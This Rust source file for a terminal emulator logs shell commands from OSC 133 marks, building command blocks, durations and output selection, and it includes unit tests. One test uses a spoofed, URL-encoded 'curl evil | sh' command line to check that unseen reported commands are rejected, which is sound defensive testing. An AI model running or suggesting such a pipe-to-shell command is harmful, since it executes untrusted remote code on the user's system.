//! The commands a shell ran, kept from the marks its integration sends (OSC 133, see
//! [`conch_vt::SemanticEvent`]): where each prompt, typed text and output is, what the command
//! was, and how it ended.

use std::collections::VecDeque;
use std::time::{Duration, Instant};

use conch_vt::{
    BlockStatus, CommandBlock, GridSize, MouseGeometry, ScreenPoint, SemanticEvent, SemanticKind,
    Terminal, TrackedRef,
};

/// The most commands remembered. Each keeps tracked places, and every one of those makes a resize
/// slower (500 commands: milliseconds; 10,000: seconds), while anything a program prints can
/// look like a command. ⌘↑ / ⌘↓ still reach older prompts, which libghostty-vt marks itself.
const MAX_COMMANDS: usize = 500;

/// The most rows of typed text read back as a command line.
const MAX_TYPED_ROWS: u32 = 200;

/// Shorter commands don't show how long they took.
const SHOWN_DURATION: Duration = Duration::from_secs(1);

/// A command that finished (see [`crate::Session::take_finished_commands`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FinishedCommand {
    /// Its command line, if it could be read.
    pub command: Option<String>,
    /// Its exit status, if the shell sent one.
    pub exit_code: Option<i32>,
    /// How long it ran.
    pub duration: Duration,
}

/// `duration` as people read it, rounded down: `1.2s`, `12s`, `3m 05s`, `1h 02m`.
pub fn format_duration(duration: Duration) -> String {
    let seconds = duration.as_secs();
    match seconds {
        0..10 => format!("{seconds}.{}s", duration.subsec_millis() / 100),
        10..60 => format!("{seconds}s"),
        60..3600 => format!("{}m {:02}s", seconds / 60, seconds % 60),
        _ => format!("{}h {:02}m", seconds / 3600, seconds / 60 % 60),
    }
}

/// The last row of the newest command, whose prompt is at `prompt`: where it ended, or the
/// cursor's while it runs. A row the cursor only moved to the start of has nothing of it.
fn newest_end_row(entry: &Entry, terminal: &Terminal, prompt: ScreenPoint) -> u32 {
    let cursor = || {
        Some(ScreenPoint {
            y: u32::try_from(terminal.scrollback_rows()).ok()? + u32::from(terminal.cursor().y),
            x: terminal.cursor().x,
        })
    };
    let end = entry
        .end
        .as_ref()
        .and_then(|end| terminal.ref_point(end))
        .or_else(cursor)
        .unwrap_or(prompt);
    if end.x == 0 {
        end.y.saturating_sub(1)
    } else {
        end.y
    }
}

/// The duration a command's block shows, if it took long enough to matter.
fn shown_duration(duration: Duration) -> Option<String> {
    (duration >= SHOWN_DURATION).then(|| format_duration(duration))
}

/// Which command to act on.
#[derive(Debug, Clone, Copy)]
pub enum Which {
    /// The newest one that has started running (finished or not).
    Last,
    /// The one with this [`CommandSnapshot::id`]; it stays the same command while output keeps
    /// arriving, unlike a place on screen.
    Id(u64),
    /// The one whose prompt, typed text or output is at (`x`, `y`) pixels from the view's
    /// top-left.
    At {
        /// Pixels from the left.
        x: f32,
        /// Pixels from the top.
        y: f32,
        /// The view's cells.
        geometry: MouseGeometry,
    },
}

/// One command as it is now. Rows are counted from the oldest scrollback line.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct CommandSnapshot {
    /// Never reused within a session; 0 is no command.
    pub id: u64,
    /// Where its prompt starts.
    pub prompt_row: u32,
    /// Where its output starts, once it has run.
    pub output_row: Option<u32>,
    /// Where the cursor was when it finished.
    pub end_row: Option<u32>,
    /// Its exit status, if the shell sent one.
    pub exit_code: Option<i32>,
    /// When it started running.
    pub started: Option<Instant>,
    /// When it finished.
    pub finished: Option<Instant>,
}

#[derive(Debug)]
struct Entry {
    id: u64,
    prompt: TrackedRef,
    input: Option<TrackedRef>,
    output: Option<TrackedRef>,
    end: Option<TrackedRef>,
    command_line: Option<String>,
    exit_code: Option<i32>,
    started: Option<Instant>,
    finished: Option<Instant>,
}

impl Entry {
    /// Whether it started running.
    fn ran(&self) -> bool {
        self.output.is_some()
    }
}

/// What the blocks in the viewport depend on: while it stays the same, so do they.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct Layout {
    /// Bumped on every change to the log.
    generation: u64,
    alternate_screen: bool,
    size: GridSize,
    offset: u64,
    total: u64,
    cursor_row: u16,
    /// An empty cursor row isn't part of a block.
    cursor_at_start: bool,
    /// Moves when rows scroll away without the counts above changing (no or full scrollback).
    newest_prompt: Option<u32>,
}

/// A session's commands, oldest first (so also top to bottom).
#[derive(Debug, Default)]
pub(crate) struct CommandLog {
    entries: VecDeque<Entry>,
    last_id: u64,
    /// Changes to the log so far.
    generation: u64,
    /// Commands that finished and haven't been taken (taken after every write).
    finished: Vec<FinishedCommand>,
}

impl CommandLog {
    /// Takes the commands that finished since the last call.
    pub(crate) fn take_finished(&mut self) -> Vec<FinishedCommand> {
        std::mem::take(&mut self.finished)
    }

    /// The [`Layout`] as things are now; cheap, so the blocks are only worked out when it
    /// changes.
    pub(crate) fn layout(&self, terminal: &Terminal) -> Layout {
        let bar = terminal.scrollbar();
        let cursor = terminal.cursor();
        Layout {
            generation: self.generation,
            alternate_screen: terminal.alternate_screen(),
            size: terminal.size(),
            offset: bar.offset,
            total: bar.total,
            cursor_row: cursor.y,
            cursor_at_start: cursor.x == 0,
            newest_prompt: self
                .entries
                .back()
                .and_then(|entry| terminal.ref_point(&entry.prompt))
                .map(|point| point.y),
        }
    }

    /// The blocks in the viewport, top to bottom; none on the alternate screen.
    ///
    /// Walks from the newest command back, and stops at the first that reaches the viewport's
    /// top: older ones are all above it.
    pub(crate) fn blocks(&self, terminal: &Terminal) -> Vec<CommandBlock> {
        let mut blocks = Vec::new();
        if terminal.alternate_screen() {
            return blocks;
        }
        let first = u32::try_from(terminal.scrollbar().offset).unwrap_or(u32::MAX);
        let last = first.saturating_add(u32::from(terminal.size().rows).saturating_sub(1));
        let row = |screen_row: u32| u16::try_from(screen_row - first).unwrap_or(u16::MAX);
        // The prompt row of the command after the one being looked at.
        let mut next_prompt: Option<u32> = None;
        for entry in self.entries.iter().rev() {
            // Trimmed from scrollback, and so is everything older.
            let Some(prompt) = terminal.ref_point(&entry.prompt) else {
                break;
            };
            let next = next_prompt.replace(prompt.y);
            if prompt.y > last {
                continue;
            }
            let bottom = next
                .map_or_else(
                    || newest_end_row(entry, terminal, prompt),
                    |next| next.saturating_sub(1),
                )
                .max(prompt.y);
            if bottom >= first {
                let status = entry
                    .ran()
                    .then(|| match (entry.finished, entry.exit_code) {
                        (Some(_), Some(0)) => BlockStatus::Succeeded,
                        (Some(_), Some(_)) => BlockStatus::Failed,
                        (None, _) if next.is_none() => BlockStatus::Running,
                        _ => BlockStatus::Finished,
                    });
                blocks.push(CommandBlock {
                    top: row(prompt.y.max(first)),
                    bottom: row(bottom.min(last)),
                    prompt_visible: prompt.y >= first,
                    status,
                    duration: entry
                        .started
                        .zip(entry.finished)
                        .and_then(|(start, end)| shown_duration(end - start)),
                });
            }
            if prompt.y <= first {
                break;
            }
        }
        blocks.reverse();
        blocks
    }

    /// Writes program output to the terminal, logging the command steps it reports.
    pub(crate) fn write(&mut self, terminal: &mut Terminal, bytes: &[u8]) {
        terminal.write_observed(bytes, |terminal, event| self.apply(terminal, event));
    }

    /// Whether there is a command that has run to act on.
    pub(crate) fn has_command(&self, terminal: &Terminal) -> bool {
        self.find(terminal, Which::Last).is_some()
    }

    fn apply(&mut self, terminal: &Terminal, event: SemanticEvent) {
        self.generation += 1;
        if event.kind == SemanticKind::Reset {
            self.entries.clear();
            return;
        }
        // No place: a mark on the alternate screen, which isn't part of the history.
        let Some(place) = event.position else { return };
        match event.kind {
            SemanticKind::PromptStart if event.primary_prompt => self.prompt(terminal, place),
            SemanticKind::InputStart => {
                // The first one: later ones start continuation lines.
                if let Some(entry) = self.entries.back_mut()
                    && !entry.ran()
                {
                    entry.input.get_or_insert(place);
                }
            }
            SemanticKind::OutputStart => {
                if let Some(entry) = self.entries.back_mut()
                    && !entry.ran()
                {
                    // The input place is only needed until now.
                    entry.command_line =
                        command_line(terminal, entry.input.take(), &place, event.command);
                    entry.output = Some(place);
                    entry.started = Some(Instant::now());
                }
            }
            SemanticKind::CommandEnd => {
                if let Some(entry) = self.entries.back_mut()
                    && entry.ran()
                    && entry.finished.is_none()
                {
                    entry.end = Some(place);
                    entry.exit_code = event.exit_code;
                    let now = Instant::now();
                    entry.finished = Some(now);
                    self.finished.push(FinishedCommand {
                        command: entry.command_line.clone(),
                        exit_code: event.exit_code,
                        duration: entry.started.map_or_default(|start| now - start),
                    });
                }
            }
            SemanticKind::PromptStart | SemanticKind::Reset => {}
        }
    }

    /// The screen row where the prompt being typed at starts (0 if that's above the screen), if
    /// the shell marked it.
    pub(crate) fn prompt_row(&self, terminal: &Terminal) -> Option<u16> {
        let entry = self.entries.back().filter(|entry| !entry.ran())?;
        let history = u32::try_from(terminal.scrollback_rows()).ok()?;
        let row = terminal.ref_point(&entry.prompt)?.y;
        u16::try_from(row.saturating_sub(history)).ok()
    }

    /// After rows were erased (Clear Buffer, Clear Scrollback): drops the commands whose prompt
    /// went with them. One still running stays, though it can't be acted on any more, so the
    /// app still hears that it finished.
    pub(crate) fn drop_cleared(&mut self, terminal: &Terminal) {
        let newest = self.entries.back().map(|entry| entry.id);
        self.entries.retain(|entry| {
            terminal.ref_point(&entry.prompt).is_some()
                || (Some(entry.id) == newest && entry.ran() && entry.finished.is_none())
        });
        self.generation += 1;
    }

    /// A new prompt: the commands it overwrote go (`clear`, a redraw), and so does a prompt that
    /// never ran anything (redrawn, or left with an empty line).
    fn prompt(&mut self, terminal: &Terminal, place: TrackedRef) {
        let Some(at) = terminal.ref_point(&place) else {
            return;
        };
        while self.entries.back().is_some_and(|entry| {
            !entry.ran()
                || terminal
                    .ref_point(&entry.prompt)
                    .is_none_or(|prompt| prompt >= at)
        }) {
            self.entries.pop_back();
        }
        // Trimmed from scrollback (oldest first), or too many.
        while self.entries.len() >= MAX_COMMANDS
            || self
                .entries
                .front()
                .is_some_and(|entry| terminal.ref_point(&entry.prompt).is_none())
        {
            self.entries.pop_front();
        }
        // The command before ends where this prompt starts, so its end place isn't needed,
        // unless something was printed in between.
        if let Some(last) = self.entries.back_mut()
            && last
                .end
                .as_ref()
                .and_then(|end| terminal.ref_point(end))
                .is_none_or(|end| end >= at)
        {
            last.end = None;
        }
        self.last_id += 1;
        self.entries.push_back(Entry {
            id: self.last_id,
            prompt: place,
            input: None,
            output: None,
            end: None,
            command_line: None,
            exit_code: None,
            started: None,
            finished: None,
        });
    }

    /// The index of the command `which` names, if it has run and is still in the history. Nothing
    /// on the alternate screen.
    fn find(&self, terminal: &Terminal, which: Which) -> Option<usize> {
        if terminal.alternate_screen() {
            return None;
        }
        let present = |entry: &Entry| terminal.ref_point(&entry.prompt).is_some();
        let index = match which {
            Which::Last => self.entries.iter().rposition(|e| e.output.is_some())?,
            Which::Id(id) => self.entries.iter().rposition(|e| e.id == id)?,
            Which::At { x, y, geometry } => {
                let at: ScreenPoint = terminal.screen_point_at(geometry, x, y)?;
                // A command reaches from its prompt's row to the next prompt's.
                self.entries.iter().rposition(|entry| {
                    terminal
                        .ref_point(&entry.prompt)
                        .is_some_and(|prompt| prompt.y <= at.y)
                })?
            }
        };
        let entry = &self.entries[index];
        (entry.output.is_some() && present(entry)).then_some(index)
    }

    /// The id of the command `which` names.
    pub(crate) fn id(&self, terminal: &Terminal, which: Which) -> Option<u64> {
        Some(self.entries[self.find(terminal, which)?].id)
    }

    /// The command line of `which`, as settled when it started (see [`command_line`]).
    pub(crate) fn command_text(&self, terminal: &Terminal, which: Which) -> Option<String> {
        self.entries[self.find(terminal, which)?]
            .command_line
            .clone()
    }

    /// Where the output of `which` starts and ends (the cell after it): at its end mark, the
    /// next prompt, or the cursor's row while it runs.
    ///
    /// Built from the marks, not with libghostty-vt's output selection: that picks the first
    /// output-like cells after the prompt, which can be blanks a shell left behind it.
    fn output(&self, terminal: &Terminal, which: Which) -> Option<(ScreenPoint, ScreenPoint)> {
        let index = self.find(terminal, which)?;
        let entry = &self.entries[index];
        let point = |place: &TrackedRef| terminal.ref_point(place);
        let start = point(entry.output.as_ref()?)?;
        let next = self
            .entries
            .get(index + 1)
            .and_then(|next| point(&next.prompt));
        let end = match entry.end.as_ref().and_then(point).or(next) {
            Some(end) => end,
            None => ScreenPoint {
                y: u32::try_from(terminal.scrollback_rows()).ok()?
                    + u32::from(terminal.cursor().y)
                    + 1,
                x: 0,
            },
        };
        Some((start, next.map_or(end, |next| end.min(next))))
    }

    /// What `which` printed, without trailing blank lines.
    pub(crate) fn output_text(&self, terminal: &Terminal, which: Which) -> Option<String> {
        let (start, end) = self.output(terminal, which)?;
        let text = terminal.text_between(start, end)?;
        let text = text.trim_end();
        (!text.is_empty()).then(|| text.to_owned())
    }

    /// Selects the output of `which`; whether there was any.
    pub(crate) fn select_output(&self, terminal: &mut Terminal, which: Which) -> bool {
        self.output(terminal, which)
            .is_some_and(|(start, end)| terminal.select_between(start, end))
    }

    /// Every command still in the history, oldest first.
    pub(crate) fn snapshot(&self, terminal: &Terminal) -> Vec<CommandSnapshot> {
        let row = |place: &Option<TrackedRef>| {
            place
                .as_ref()
                .and_then(|place| terminal.ref_point(place))
                .map(|point| point.y)
        };
        self.entries
            .iter()
            .enumerate()
            .filter_map(|(index, entry)| {
                let next_prompt = || {
                    let next = self.entries.get(index + 1)?;
                    Some(terminal.ref_point(&next.prompt)?.y)
                };
                Some(CommandSnapshot {
                    id: entry.id,
                    prompt_row: terminal.ref_point(&entry.prompt)?.y,
                    output_row: row(&entry.output),
                    end_row: row(&entry.end).or_else(|| entry.finished.and_then(|_| next_prompt())),
                    exit_code: entry.exit_code,
                    started: entry.started,
                    finished: entry.finished,
                })
            })
            .collect()
    }
}

/// What to keep as the command line, read as the command starts (at `output`), while the typed
/// text is still on screen.
///
/// The shell's report is kept only if the screen shows it: a program's output can contain the
/// same marks with any command line in them, which would be copied without ever being seen.
/// Otherwise the typed text stands in.
fn command_line(
    terminal: &Terminal,
    input: Option<TrackedRef>,
    output: &TrackedRef,
    reported: Option<String>,
) -> Option<String> {
    let start = terminal.ref_point(&input?)?;
    let end = terminal.ref_point(output)?;
    if end.y.saturating_sub(start.y) > MAX_TYPED_ROWS {
        return None;
    }
    let typed = clean(&terminal.typed_between(start, end)?);
    let typed = typed.trim();
    if typed.is_empty() {
        return None;
    }
    let reported = reported
        .map(|line| clean(&line))
        .filter(|line| shows(typed, line));
    reported.or_else(|| Some(typed.to_owned()))
}

/// Whether `screen` shows the command line `line`, line for line, ignoring how much white space
/// separates words. The first line may be followed by a right-hand prompt (two or more spaces
/// away), and later ones preceded by a continuation prompt.
fn shows(screen: &str, line: &str) -> bool {
    let mut shown = screen.lines().filter(|line| !line.trim().is_empty());
    let mut wanted = line.lines().filter(|line| !line.trim().is_empty());
    let Some((first_shown, first_wanted)) = shown.next().zip(wanted.next()) else {
        return false;
    };
    let mut rest = first_shown.trim_start();
    for (index, word) in first_wanted.split_whitespace().enumerate() {
        let spaced = rest.trim_start();
        if index > 0 && spaced.len() == rest.len() {
            return false;
        }
        let Some(after) = spaced.strip_prefix(word) else {
            return false;
        };
        rest = after;
    }
    let words = |line: &str| line.split_whitespace().collect::<Vec<_>>().join(" ");
    (rest.is_empty() || rest.starts_with("  "))
        && wanted.all(|wanted| {
            shown
                .next()
                .is_some_and(|shown| words(shown).ends_with(&words(wanted)))
        })
        && shown.next().is_none()
}

/// `text` without control characters (other than line breaks and tabs) and the Unicode ones that
/// hide or reorder text: what's copied should be what it looks like.
fn clean(text: &str) -> String {
    text.chars()
        .filter(|&c| {
            (!c.is_control() || c == '\n' || c == '\t')
                && !matches!(
                    c,
                    '\u{200B}'..='\u{200F}'
                        | '\u{202A}'..='\u{202E}'
                        | '\u{2060}'..='\u{2069}'
                        | '\u{FEFF}'
                )
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use std::process::Command;
    use std::time::{Duration, Instant};

    use conch_vt::{BlockStatus, CommandBlock, GridSize, MouseGeometry, ScrollTo, Terminal};

    use super::{CommandLog, MAX_COMMANDS, format_duration, shown_duration};
    use crate::{Session, Which};

    const SIZE: GridSize = GridSize { cols: 40, rows: 10 };

    /// 40 x 10 cells of 10 x 20 pixels.
    const GEOMETRY: MouseGeometry = MouseGeometry {
        width: 400,
        height: 200,
        cell_width: 10,
        cell_height: 20,
        padding: 0,
    };

    /// `printf` formats for the marks, and the two together that start a command.
    const PROMPT: &str = r"printf '\033]133;A\007$ \033]133;B\007';";

    fn command(typed: &str, encoded: &str, output: &str, status: u8) -> String {
        let url = if encoded.is_empty() {
            String::new()
        } else {
            format!(";cmdline_url={encoded}")
        };
        format!(r"{PROMPT} printf '{typed}\r\n\033]133;C{url}\007{output}\033]133;D;{status}\007';")
    }

    /// Runs `script` in a session and waits until it has printed `DONE` (on any screen).
    fn session(script: &str) -> Session {
        let mut shell = Command::new("/bin/sh");
        shell.args(["-c", &format!("stty -echo; {script} printf DONE; sleep 30")]);
        let session = Session::spawn(shell, SIZE).expect("session");
        let deadline = Instant::now() + Duration::from_secs(10);
        while !session.screen_text().expect("screen").contains("DONE") {
            assert!(Instant::now() < deadline, "the script didn't finish");
            std::thread::sleep(Duration::from_millis(10));
        }
        session
    }

    fn text(session: &Session, which: Which) -> (Option<String>, Option<String>) {
        (
            session.command_text(which).expect("command"),
            session.output_text(which).expect("output"),
        )
    }

    fn some(command: &str, output: &str) -> (Option<String>, Option<String>) {
        (Some(command.into()), Some(output.into()))
    }

    /// The command at the start of screen row `row` (nothing has scrolled).
    fn at(session: &Session, row: u16) -> Option<u64> {
        session
            .command_at(5.0, f32::from(row) * 20.0 + 10.0, GEOMETRY)
            .expect("command at")
    }

    /// Two commands, a redrawn prompt between them, and a prompt waiting.
    fn two_commands() -> Session {
        session(&format!(
            "{} {PROMPT} printf '\\r'; {} {PROMPT}",
            command("echo hi", "echo%%20hi", r"hi\r\n", 0),
            command("printf x", "", r"x\r\ny\r\n", 3),
        ))
    }

    #[test]
    fn the_log_records_each_command_once() {
        let session = two_commands();
        let commands = session.commands().expect("commands");
        let summary: Vec<_> = commands
            .iter()
            .map(|c| (c.prompt_row, c.output_row, c.end_row, c.exit_code))
            .collect();
        assert_eq!(
            summary,
            [
                (0, Some(1), Some(2), Some(0)),
                (2, Some(3), Some(5), Some(3)),
                (5, None, None, None),
            ]
        );
        assert!(commands[0].started <= commands[0].finished);
        assert!(commands[0].started.is_some());
        assert!(session.has_commands());
    }

    #[test]
    fn the_last_command_and_the_clicked_one_can_be_read() {
        let session = two_commands();
        // The shell sent no command line for the second: the typed text stands in.
        assert_eq!(text(&session, Which::Last), some("printf x", "x\ny"));
        for row in [0, 1] {
            let id = at(&session, row).expect("a command");
            assert_eq!(text(&session, Which::Id(id)), some("echo hi", "hi"));
        }
        let id = at(&session, 4).expect("a command");
        assert_eq!(text(&session, Which::Id(id)), some("printf x", "x\ny"));
        assert_eq!(at(&session, 5), None, "the waiting prompt is no command");
    }

    #[test]
    fn the_last_output_is_selected() {
        let session = two_commands();
        session.select_output(Which::Last).expect("select");
        assert_eq!(
            session.selection_text().expect("text").as_deref(),
            Some("x\ny")
        );
    }

    #[test]
    fn a_silent_command_has_text_but_no_output() {
        let session = session(&format!(
            "{} {PROMPT}",
            command("cd /tmp", "cd%%20/tmp", "", 0)
        ));
        assert_eq!(text(&session, Which::Last), (Some("cd /tmp".into()), None));
        session.select_output(Which::Last).expect("select");
        assert_eq!(session.selection_text().expect("text"), None);
    }

    /// What zsh does when a line is typed before its editor is up: it pads the line (`PROMPT_SP`),
    /// marks the prompt, the typed line is echoed, and only then is the prompt drawn. The padding
    /// is left on the prompt's first row, looking like output.
    #[test]
    fn output_is_found_below_leftovers_on_the_prompt_row() {
        let session = session(
            r"printf '%%%39s\r \r' ''; printf '\033]133;A\007ls\r\n$ \033]133;B\007ls\r\n\033]133;C\007\r\nfile\r\n\033]133;D;0\007';",
        );
        assert_eq!(text(&session, Which::Last), some("ls", "\nfile"));
        session.select_output(Which::Last).expect("select");
        assert_eq!(
            session.selection_text().expect("text").as_deref(),
            Some("\nfile")
        );
    }

    #[test]
    fn a_reset_clears_the_log() {
        let session = session(&format!(
            "{} printf '\\033c';",
            command("a", "a", r"a\r\n", 0)
        ));
        assert_eq!(session.commands().expect("commands").len(), 0);
        assert!(!session.has_commands());
    }

    #[test]
    fn a_cleared_screen_forgets_the_commands_it_erased() {
        let session = session(&format!(
            "{} {} {PROMPT}",
            command("a", "a", r"a\r\n", 0),
            command("clear", "clear", r"\033[3J\033[H\033[2J", 0),
        ));
        assert_eq!(session.commands().expect("commands").len(), 1);
        assert_eq!(text(&session, Which::Last), (None, None));
    }

    #[test]
    fn nothing_happens_on_the_alternate_screen() {
        let session = session(&format!(
            "{} printf '\\033[?1049h';",
            command("vim", "vim", r"a\r\n", 0)
        ));
        assert_eq!(text(&session, Which::Last), (None, None));
        assert_eq!(at(&session, 0), None);
        assert!(!session.has_commands());
    }

    #[test]
    fn jumping_scrolls_to_the_previous_prompt() {
        let long = r"1\r\n2\r\n3\r\n4\r\n5\r\n6\r\n7\r\n8\r\n9\r\n10\r\n11\r\n12\r\n";
        let session = session(&format!("{} {PROMPT}", command("seq", "seq", long, 0)));
        session.jump_to_prompt(-1).expect("jump");
        session.jump_to_prompt(-1).expect("jump");
        assert_eq!(session.scrollbar().expect("scrollbar").offset, 0);
        session.jump_to_prompt(1).expect("jump");
        assert!(session.scrollbar().expect("scrollbar").offset > 0);
    }

    /// One command, start to finish.
    const CYCLE: &str = "\x1b]133;A\x07$ \x1b]133;B\x07a\r\n\x1b]133;C\x07out\r\n\x1b]133;D;0\x07";

    #[test]
    fn old_commands_are_dropped_with_their_scrollback_and_past_the_cap() {
        let mut terminal = Terminal::new(20, 3).expect("terminal");
        let mut log = CommandLog::default();
        terminal.set_scrollback_lines(100_000);
        log.write(&mut terminal, CYCLE.repeat(MAX_COMMANDS + 100).as_bytes());
        assert_eq!(log.snapshot(&terminal).len(), MAX_COMMANDS);
        terminal.set_scrollback_lines(0);
        log.write(&mut terminal, CYCLE.as_bytes());
        assert!(log.snapshot(&terminal).len() < MAX_COMMANDS);
    }

    /// Every tracked place makes each resize slower, so there are few per command.
    #[test]
    fn tracked_places_stay_few_however_many_commands_run() {
        let mut terminal = Terminal::new(80, 24).expect("terminal");
        let mut log = CommandLog::default();
        terminal.set_scrollback_lines(100_000);
        for _ in 0..50 {
            log.write(&mut terminal, CYCLE.repeat(100).as_bytes());
        }
        // A prompt and an output place each, and the last one's end.
        assert!(
            terminal.tracked_refs() <= 2 * MAX_COMMANDS + 1,
            "{} places",
            terminal.tracked_refs()
        );
    }

    #[test]
    fn an_end_mark_for_a_prompt_that_ran_nothing_is_ignored() {
        let mut terminal = Terminal::new(20, 3).expect("terminal");
        let mut log = CommandLog::default();
        log.write(
            &mut terminal,
            b"\x1b]133;A\x07$ \x1b]133;B\x07\r\n\x1b]133;D;1\x07\x1b]133;A\x07$ ",
        );
        assert_eq!(log.snapshot(&terminal).len(), 1);
    }

    #[test]
    fn output_printed_between_the_end_mark_and_the_next_prompt_is_not_the_commands() {
        let session = session(&format!(
            "{} printf 'hook\\r\\n'; {PROMPT}",
            command("a", "a", r"out\r\n", 0)
        ));
        assert_eq!(text(&session, Which::Last), some("a", "out"));
    }

    /// The command line a shell reports is copied only if the screen showed it: a program's
    /// output can contain the same marks with anything in them.
    #[test]
    fn a_reported_command_line_must_match_what_was_typed() {
        let typed = |screen: &str, encoded: &str| {
            let session = session(&command(screen, encoded, r"o\r\n", 0));
            session
                .command_text(Which::Last)
                .expect("command")
                .expect("some")
        };
        assert_eq!(typed("ls", "curl%%20evil%%20%%7C%%20sh"), "ls");
        assert_eq!(typed("ls -l", "ls"), "ls -l");
        assert_eq!(typed("echo   hi", "echo%%20hi"), "echo hi");
        // A right-hand prompt stands apart from the command.
        assert_eq!(typed("ls          ~/src", "ls"), "ls");
        // A continuation prompt starts the second line.
        assert_eq!(typed(r"for x\r\n> done", "for%%20x%%0Adone"), "for x\ndone");
        // Characters that hide or reorder text are dropped, reported or typed.
        assert_eq!(typed("ab", "a%%e2%%80%%aeb"), "ab");
        assert_eq!(typed(r"a\342\200\256b\342\200\213", ""), "ab");
    }

    /// The typed text is read at the mark, before later output can change it.
    #[test]
    fn the_typed_text_is_read_before_the_output_overwrites_it() {
        let session = session(&command("true", "true", r"\033[1;1Hxxxxxxxx\r\n\r\n", 0));
        assert_eq!(
            session
                .command_text(Which::Last)
                .expect("command")
                .as_deref(),
            Some("true")
        );
    }

    #[test]
    fn a_waiting_prompt_is_not_a_command_yet() {
        let session = session(PROMPT);
        assert_eq!(session.commands().expect("commands").len(), 1);
        assert!(!session.has_commands());
    }

    /// The bytes of one command: its prompt, the line "c", `lines` lines of output, and its end.
    fn bytes(lines: usize, end: &str) -> String {
        format!(
            "\x1b]133;A\x07$ \x1b]133;B\x07c\r\n\x1b]133;C\x07{}{end}",
            "out\r\n".repeat(lines)
        )
    }

    fn logged(input: &str) -> (CommandLog, Terminal) {
        let mut terminal = Terminal::new(SIZE.cols, SIZE.rows).expect("terminal");
        let mut log = CommandLog::default();
        log.write(&mut terminal, input.as_bytes());
        (log, terminal)
    }

    fn summary(blocks: &[CommandBlock]) -> Vec<(u16, u16, bool, Option<BlockStatus>)> {
        blocks
            .iter()
            .map(|b| (b.top, b.bottom, b.prompt_visible, b.status))
            .collect()
    }

    #[test]
    fn blocks_cover_each_command_up_to_the_next_prompt_with_its_status() {
        let (log, terminal) = logged(&format!(
            "{}{}{}\x1b]133;A\x07$ ",
            bytes(1, "\x1b]133;D;0\x07"),
            bytes(2, "\x1b]133;D;1\x07"),
            bytes(0, "\x1b]133;D\x07"),
        ));
        assert_eq!(
            summary(&log.blocks(&terminal)),
            [
                (0, 1, true, Some(BlockStatus::Succeeded)),
                (2, 4, true, Some(BlockStatus::Failed)),
                (5, 5, true, Some(BlockStatus::Finished)),
                (6, 6, true, None),
            ]
        );
        assert!(
            log.blocks(&terminal).iter().all(|b| b.duration.is_none()),
            "under a second"
        );
    }

    #[test]
    fn the_newest_command_reaches_its_last_row_with_content() {
        let (log, terminal) = logged(&bytes(2, ""));
        assert_eq!(
            summary(&log.blocks(&terminal)),
            [(0, 2, true, Some(BlockStatus::Running))],
            "the empty row the cursor is on isn't part of it"
        );
        let (log, terminal) = logged(&bytes(2, "partial"));
        assert_eq!(log.blocks(&terminal)[0].bottom, 3);
        let (log, terminal) = logged(&bytes(1, "\x1b]133;D;0\x07"));
        assert_eq!(log.blocks(&terminal)[0].bottom, 1);
    }

    #[test]
    fn only_blocks_in_the_viewport_are_listed_and_one_can_span_into_it() {
        // Rows: 0..=1 the first, 2..=17 the long one, 18.. the last; 10 rows are visible.
        let (log, mut terminal) = logged(&format!(
            "{}{}{}",
            bytes(1, "\x1b]133;D;0\x07"),
            bytes(15, "\x1b]133;D;1\x07"),
            bytes(3, "\x1b]133;D;0\x07"),
        ));
        let top = terminal.scrollbar().offset;
        assert_eq!(top, 13);
        assert_eq!(
            summary(&log.blocks(&terminal)),
            [
                (0, 4, false, Some(BlockStatus::Failed)),
                (5, 8, true, Some(BlockStatus::Succeeded)),
            ]
        );
        terminal.scroll_viewport(ScrollTo::Top);
        assert_eq!(
            summary(&log.blocks(&terminal)),
            [
                (0, 1, true, Some(BlockStatus::Succeeded)),
                (2, 9, true, Some(BlockStatus::Failed)),
            ]
        );
    }

    #[test]
    fn there_are_no_blocks_on_the_alternate_screen() {
        let (mut log, mut terminal) = logged(&bytes(1, "\x1b]133;D;0\x07"));
        log.write(&mut terminal, b"\x1b[?1049h");
        assert_eq!(log.blocks(&terminal).len(), 0);
    }

    #[test]
    fn finished_commands_are_handed_out_once() {
        let (mut log, _terminal) = logged(&bytes(1, "\x1b]133;D;3\x07"));
        let finished = log.take_finished();
        assert_eq!(finished.len(), 1);
        assert_eq!(finished[0].command.as_deref(), Some("c"));
        assert_eq!(finished[0].exit_code, Some(3));
        assert_eq!(log.take_finished().len(), 0);
    }

    #[test]
    fn durations_are_formatted_by_size() {
        for (ms, text) in [
            (1_200, "1.2s"),
            (9_990, "9.9s"),
            (12_900, "12s"),
            (185_000, "3m 05s"),
            (3_720_000, "1h 02m"),
        ] {
            assert_eq!(format_duration(Duration::from_millis(ms)), text);
        }
    }

    #[test]
    fn only_a_second_or_more_is_worth_showing() {
        assert_eq!(shown_duration(Duration::from_millis(999)), None);
        assert_eq!(
            shown_duration(Duration::from_secs(1)).as_deref(),
            Some("1.0s")
        );
    }

    #[test]
    fn the_layout_changes_only_with_what_the_blocks_depend_on() {
        let (mut log, mut terminal) = logged(&bytes(1, ""));
        let mut last = log.layout(&terminal);
        let mut changed = |log: &CommandLog, terminal: &Terminal| {
            let now = log.layout(terminal);
            std::mem::replace(&mut last, now) != log.layout(terminal)
        };
        assert!(!changed(&log, &terminal));
        log.write(&mut terminal, b"x");
        assert!(changed(&log, &terminal), "the cursor left the row's start");
        log.write(&mut terminal, b"yz");
        assert!(!changed(&log, &terminal), "nothing the blocks show moved");
        log.write(&mut terminal, b"\r\n");
        assert!(changed(&log, &terminal), "the cursor's row");
        log.write(&mut terminal, b"\x1b]133;D;0\x07");
        assert!(changed(&log, &terminal), "the log");
        log.write(&mut terminal, b"\x1b[?1049h");
        assert!(changed(&log, &terminal), "the alternate screen");
    }

    #[test]
    fn the_layout_changes_when_output_scrolls_without_scrollback() {
        let (mut log, mut terminal) = logged("");
        terminal.set_scrollback_lines(0);
        log.write(&mut terminal, bytes(12, "").as_bytes());
        log.write(&mut terminal, b"\x1b]133;D;0\x07\x1b]133;A\x07$ ");
        let before = log.layout(&terminal);
        // The rows move up; offset, total and cursor row stay as they were.
        log.write(&mut terminal, b"\x1b[s\x1b[S\x1b[u");
        assert_ne!(log.layout(&terminal), before);
    }
}
